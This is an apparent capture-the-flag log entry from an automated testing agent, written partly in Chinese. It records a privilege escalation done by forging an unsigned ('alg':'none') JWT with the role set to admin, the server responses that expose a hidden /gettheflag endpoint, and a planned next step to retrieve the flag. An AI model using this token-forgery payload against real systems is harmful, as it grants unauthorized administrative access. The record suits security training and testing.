# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 提权成功且发现隐藏端点/gettheflag，落档证据

## Params

```json
{"@action":"output_evidence","evidence":"## 新增事实发现\n\n- 构造 admin payload token: `eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VybmFtZSI6InVzZXIiLCJyb2xlIjoiYWRtaW4ifQ.`\n- GET /profile + Cookie: token=\u003cadmin_token\u003e → 200 OK, 响应体 `\u003ch1\u003eADMIN\u003c/h1\u003e\u003ca style=\"display:none\" href=\"/gettheflag\"\u003eGet the Flag\u003c/a\u003e`\n- 对照: 原始 user token 访问 /profile → 200 OK, 响应体 `\u003ch1\u003eUSER\u003c/h1\u003e`\n- 行为差异确认: role 字段控制权限，admin 角色可见隐藏链接 `/gettheflag`\n- 新发现 URL: /gettheflag (隐藏端点，仅 admin 角色可触发显示)","human_readable_thought":"提权成功且发现隐藏端点/gettheflag，落档证据","identifier":"evidence_admin_token_profile","next_movements":[{"content":"payload权限字段篡改 - 已完成，admin token 被接受，/profile 返回 ADMIN 并暴露 /gettheflag 链接","id":"payload_role_escalation","op":"done"},{"content":"使用 admin token 访问 /gettheflag 获取 flag","id":"access_gettheflag_endpoint","op":"add"}]}
```

